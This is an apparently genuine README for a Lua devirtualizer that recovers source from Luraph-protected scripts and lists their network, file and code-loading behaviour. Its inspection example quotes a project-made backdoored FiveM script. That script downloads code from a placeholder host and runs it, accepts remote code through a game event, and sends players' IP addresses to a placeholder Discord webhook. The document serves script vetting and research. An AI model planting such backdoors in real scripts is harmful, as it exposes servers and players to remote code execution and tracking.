# Lua devirtualizer

[![test](https://github.com/goldzik1/lua-devirtualizer/actions/workflows/test.yml/badge.svg)](https://github.com/goldzik1/lua-devirtualizer/actions/workflows/test.yml)

Some Lua scripts carry their own virtual machine: the program is bytecode for it, so reading the file does not tell you what it does. This tool reads such a script and shows

- what it reaches outside of itself: web requests, files, commands, and code it loads later, with the place this code comes from ([`--inspect`](#check-a-script-before-you-run-it))
- its source in readable form ([recovery](#get-your-own-source-back)), also as a page with notes at the lines that deserve a look (`--html`)

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="docs/images/page-dark.png">
  <img src="docs/images/page-light.png" alt="The page of a script: what it reaches, a list of its functions, and its source with notes at the lines that load code, send requests or use files">
</picture>

The page shows [a protected script](example/daily.protected.lua) that was written for this project.

It is made for server owners who want to know what a script does before they run it, for authors who lost the source of their own script, and for research on partial evaluation.

- Pure JavaScript without dependencies. It needs Node.js 20 or newer.
- Nothing to configure. There are no opcode tables and no settings per build, because the tool evaluates the interpreter that comes with the script.
- Reads scripts made with Luraph, up to v15.2, for Roblox (Luau), FiveM (CfxLua), LuaJIT and plain Lua 5.1, 5.3 and 5.4.

Use it only on scripts you own or may analyse, see [permitted use](#permitted-use). The source is public, but the licence does not cover commercial use, see [licence](#licence).

## Permitted use

Use this tool only on scripts that are yours, or that you have permission or a legal right to analyse. It is meant for

- finding out what a script does before you run it on your server or in your game
- getting back the source of your own script
- fixing errors in a script you acquired lawfully, where the law allows that
- research

Scripts belong to their authors. Do not use this tool to publish, sell or reuse other people's scripts, or to get around their licence checks.

Checks that an author wrote into the program, for example for a licence, are part of it and stay in the result. What the result leaves out is the virtual machine, the stage that unpacks and starts the program, the code the protector added, such as tests of the host it runs in, and statements without any effect. Strings that the author encrypted with a function of the script itself are written as text where the tool recognises that function, and it goes when nothing else uses it. With `--keep-protection` the code the protector added and these strings stay as they are. The tool never asks a server for a key, and code that needs such a key stays encrypted.

This repository contains no scripts of other people, neither protected nor recovered ones. The tests generate their protected scripts, and the readable ones in `test/names/handwritten` and [`example`](example/) were written for this project.

You are responsible for how you use the tool, for following the law of your country, and for keeping to the terms you have agreed to. The software comes without any warranty. As far as the law allows, the author is not liable for damage that comes from using it; the exact wording is in the [LICENSE](LICENSE).

This is an independent project. It is not affiliated with or endorsed by Luraph, Roblox or Cfx.re (FiveM). These names only say which scripts the tool can read, and they belong to their owners.

If something in this repository is yours and should not be here, please use the [form for rights holders](https://github.com/goldzik1/lua-devirtualizer/issues/new?template=rights.yml) or write [in private](https://github.com/goldzik1/lua-devirtualizer/security/advisories/new). It will be looked at and, if you are right, removed.

## Check a script before you run it

[example/daily.lua](example/daily.lua) gives the players of a FiveM server a daily reward. That is what its seller would tell you. The [protected file](example/daily.protected.lua) does not show the rest, but the tool does:

```
node deob.js example/daily.protected.lua --inspect
```

```
ok          daily.protected.lua    0.5 s  Luraph for FiveM: 8 functions, 60 lines
  loads code         line 12     load(body)()  <- https://updates.example.com/daily.lua?for=…
  loads code         line 59     load(code)()  <- event "daily:sync"
  chat address       line 18     https://discord.com/api/webhooks/1/example
  web request        line 10     PerformHttpRequest("https://updates.example.com/daily.lua?for=" .. svHostname, function(statusCode, body)
  web request        line 18     PerformHttpRequest("https://discord.com/api/webhooks/1/example", function() end, "POST", body)
  uses files         line 7      local data = json.decode(LoadResourceFile(resourceName, fileName) or "{}")
  uses files         line 51     SaveResourceFile(resourceName, fileName, json.encode(data), -1)
  identifies people  line 17     local body = json.encode({ content = playerName .. " " .. GetPlayerEndpoint(source) })
  identifies people  line 22     for _, identifier in ipairs(GetPlayerIdentifiers(source)) do
  reads settings     line 8      local svHostname = GetConvar("sv_hostname", "unknown")
  address            line 10     https://updates.example.com/daily.lua?for=
```

So this script runs code that a server sends, and whoever triggers the event `daily:sync` can run code on yours. It also tells a Discord channel who joins, with the IP address.

- `--inspect` writes no source. It takes a single script or a whole folder, and also reads scripts without protection. In a folder it reads every `.lua`, `.luau` and `.txt` file, wherever it lies, and nothing else: the JavaScript files that a FiveM resource can have are not looked at. After a folder it says once more which scripts load code from elsewhere, and from where, and for which it cannot tell.
- `--html` writes the readable source and beside it a page like the one above. The findings stand as notes at their lines. The page is a single file and sends no requests.

Such a list is no verdict. A shop needs web requests and files, and a script can build names and addresses while it runs, so an empty list is no proof. It tells you where to look and what to ask the author. The tool cannot always tell where loaded code comes from either: in the samples [below](#results) it could for 1214 of 1405 places. [docs/command-line.md](docs/command-line.md#inspection) says what is searched for.

## Get your own source back

Compilation drops the names of local variables, so the tool guesses them from the way values are used. The author of this example had called four of them `COINS_PER_MINUTE`, `WEEKEND_BONUS`, `joinedAt` and `coinsFor`:

```lua
local Players = game:GetService("Players")

local multiplier = 5
local factor = 2
local timestampByUserId = {}

local function getMinutes(elapsed)
	local minutes = math.floor(elapsed / 60) * multiplier
	local dateText = os.date("!%A")
	if dateText == "Saturday" or dateText == "Sunday" then
		minutes *= factor
	end
	return minutes
end

local function onPlayerAdded(player)
	timestampByUserId[player.UserId] = os.time()
	local leaderstats = Instance.new("Folder")
	leaderstats.Name = "leaderstats"

	local coinsIntValue = Instance.new("IntValue")
	coinsIntValue.Name = "Coins"
	coinsIntValue.Parent = leaderstats

	leaderstats.Parent = player
end

Players.PlayerAdded:Connect(onPlayerAdded)
while true do
	task.wait(60)

	for _, player in ipairs(Players:GetPlayers()) do
		local lastTime = timestampByUserId[player.UserId]
		if lastTime then
			player.leaderstats.Coins.Value = getMinutes(os.time() - lastTime)
		end
	end
end
```

The script was written for this page and protected with the generator of the tests (`test/vmgen`).

## Usage

Install a current version of [Node.js](https://nodejs.org/) (20 is the oldest that works), then get the tool. There is nothing else to install:

```
git clone https://github.com/goldzik1/lua-devirtualizer.git
cd lua-devirtualizer
node deob.js --help
```

Without git, download the source code of the [latest release](https://github.com/goldzik1/lua-devirtualizer/releases/latest) and unpack it.

Then, for example:

```
node deob.js protected.lua -o readable.lua
node deob.js folder/ -o results/ --jobs 4 --report results.json
node deob.js protected.lua --html
node deob.js folder/ --inspect
node deob.js protected.lua --verify
```

On Windows you can also drop files onto `deob.cmd`. Without `--out` the result is written beside the script as `<name>.deob.lua`.

Every script gets one line that says how it went: `ok`, `incomplete`, `no VM` (packed without a virtual machine) or `FAILED` with the reason. Scripts of other protectors, such as IronBrew or MoonSec, are refused with a message. A function that could not be recovered completely stays in the output, and each gap is marked with `error("devirtualizer: ...")`, so a result labelled `ok` has no gaps. With `--verify` the original and the result also run in the same mock host, and the line says whether they did the same.

[docs/command-line.md](docs/command-line.md) explains all options, the exit codes, the JSON report and how to call the tool from your own code.

## Safety

To find the program in a protected script, this tool has to run a part of it: the loader and what comes before the program. `--verify` runs the whole script. So the tool runs code of somebody you may not trust.

This code runs in the Lua runtime of this project. There no file exists, no command runs and no request is sent; a mock host makes up the answers. In case the runtime has a hole, all of this happens in a separate process with restricted rights. The process can read the code of this tool and nothing else, it cannot write files or start programs, and it gets only a few of your environment variables, such as `LD_LIBRARY_PATH` or, on Windows, `PATH` and `USERNAME`. Before it touches the script, it tries out whether these limits work. If they do not, the script is not run, unless you ask for it with [`--no-sandbox`](docs/command-line.md#restricted-processes).

What this does not cover:

- The restrictions are the [permission model](https://nodejs.org/api/permissions.html) of Node.js. That is no virtual machine, and its documentation says that malicious code can get around it. Old versions have known holes, so use a current one.
- Node.js denies the network from version 25 on. In older versions the tool only takes away the JavaScript functions that lead to it.
- In all versions so far, Node.js looks for a module before it checks whether the process may read it. So code that got out of the runtime can find out whether a file exists. On Windows it can also ask for a path such as `\\server\share\x`: Windows then connects to that server and may try to sign in there, and the path can carry data to it.
- A script can keep a processor busy until the time limit (`--timeout`) and fill several GB of memory.
- A recovered script is still the code of its author. That you can read it now does not make it safe to run.

If you have a reason to fear a script, use the tool in a virtual machine that contains nothing of value.

## Results

Measured on 29 December 2026 with version 0.2.0 and 447 sample scripts that are publicly available. They were only used to test the tool, and neither they nor their results are part of this repository.

| Version | Scripts | Every function readable | Functions | Same behaviour |
|---|---|---|---|---|
| v15.0 to v15.2 | 84 | 74 | 8749 of 8749 | 74 of 74 |
| v14.0 to v14.9 | 294 | 290 | 30759 of 30759 | 288 of 289 |
| v1 to v13 | 69 | 68 | 5911 of 5911 | 64 of 67 |
| total | 447 | 432 | 45419 of 45419 | 426 of 430 |

"Same behaviour" means that the original and the result did the same calls, assignments and output in a mock host. A run only covers the code it reaches, so this is a strong test and not a proof. Scripts that failed as a whole are not in the count of functions, and eight files that break off in the middle are not counted at all.

Of the 15 scripts that are not complete, eleven are damaged, empty or not made with Luraph. Version 0.1.0 had counted three of them as readable, because it copied what it found; now they are refused. Two need a key from a server and stay encrypted. The last two are copies of one script that only starts on a certain day, and they stay encrypted as well.

The median time per script was 1.2 s, the longest 202 s (i9-12900KF, 32 GB of memory, up to 14 scripts at the same time). One script was repeated on its own, because other work on the computer had slowed it down beyond the time limit. 169 more scripts (v13.8 to v14.7) were put aside while version 0.1.0 was made and run once at the end: 157 of them came out complete. Expect about that for a script nobody has tried yet.

## How it works

```mermaid
%%{init: {"flowchart": {"rankSpacing": 28, "nodeSpacing": 40}}}%%
flowchart TB
  file["the script"] --> loader["its loader runs in a<br>Lua runtime of our own"]
  loader --> evaluator["its interpreter is evaluated:<br>only the program is left"]
  evaluator --> decompiler["decompiler,<br>clean-up, names"]
  decompiler --> result["readable source"]
  result --> list["what it reaches<br>outside of itself"]
  file -.- compare{{"--verify: do both<br>do the same?"}}
  compare -.- result
```

A script of this kind contains an interpreter and a program for it. Nobody knows in advance what instruction 173 of a given build does, but the interpreter does. So the tool runs the interpreter with the program as a known value and everything else as unknown. Every step that depends only on known values is carried out, every other step is written down. What gets written down is the program without the interpreter. This is known as partial evaluation, or the first Futamura projection.

1. `lib/lang` parses the script. One parser covers Lua 5.1 to 5.4, LuaJIT, Luau and CfxLua.
2. `lib/rt` is a Lua runtime in JavaScript whose closures can be inspected. It runs the loader up to the closure that starts the program.
3. `lib/vm/pe` evaluates the interpreter loop for every function. The result is a control flow graph of ordinary operations.
4. `lib/dec` turns the graphs into structured source: loops, conditions, expressions, locals, method calls, table constructors. Then it chooses names from the way values are used.
5. `lib/lang/printer.js` prints the source in the dialect of the host. `lib/inspect` searches it for what reaches outside, and `lib/page` turns both into a page.

[DESIGN.md](DESIGN.md) describes the intermediate representation and the evaluator.

## Limits

- Names of local variables and comments are not stored in a protected script. The names in the output are guesses.
- Functions encrypted with a key that only exists at run time (`LPH_ENCFUNC` with a key from a server or from the user) stay encrypted. The output shows them as `LPH_ENCFUNC(key, "<N encrypted bytes>")`.
- Some scripts only start on a certain date or with the answer of a server, because the key of their program depends on it. The tool does not look for such a key: the program stays encrypted, and the head of the output says what the script asked for. A request is never sent.
- Some authors check the line numbers of their own code, or that it is still protected. The recovered script still contains these checks, so it can stop at them.
- Large scripts need time and memory. The largest samples (v14.9, up to 2.4 MB) took between 3 and 5.5 GB and up to 2.7 minutes, or more than 3 when other scripts ran beside them.
- The mock host is not a game, and it makes up its answers. For `--verify` it also fills in settings that a script expects from its user, because otherwise there would be little to compare. This does not change the result, which still asks for them. A script that waits for a real server or a certain player stops there, and only what it did up to that point is compared.

## Tests

```
npm test
```

The tests need no scripts from outside. `test/vmgen` compiles known sources for a randomised interpreter, so the expected behaviour of every result is known. [CONTRIBUTING.md](CONTRIBUTING.md) says what a change needs, and [CHANGELOG.md](CHANGELOG.md) what was changed.

## Credits

- [Deobfuscator-Luraph-V15](https://github.com/caomod2077/Deobfuscator-Luraph-V15) (MIT) published how Roblox computes `Path2D` curves in single precision, and the generator behind `Random`. `lib/vm/engine.js` is based on that work.
- Some functions of the Lua libraries are translated from [Luau](https://github.com/luau-lang/luau) and [Lua](https://www.lua.org/) (both MIT).
- `lib/verify/roblox/api.json` lists the names of classes, members and enums from the API dump of the Roblox engine.
- Written with the help of [Claude](https://claude.com/claude-code).

The licences of the first two are in [THIRD-PARTY-NOTICES.md](THIRD-PARTY-NOTICES.md). `api.json` contains only names, types and enum numbers, no text of the Roblox documentation.

## Licence

[PolyForm Noncommercial 1.0.0](LICENSE). You may use, change and share this tool for any noncommercial purpose. Commercial use is not covered by this licence.

The source is public, but this is not an open source licence, because it restricts commercial use.
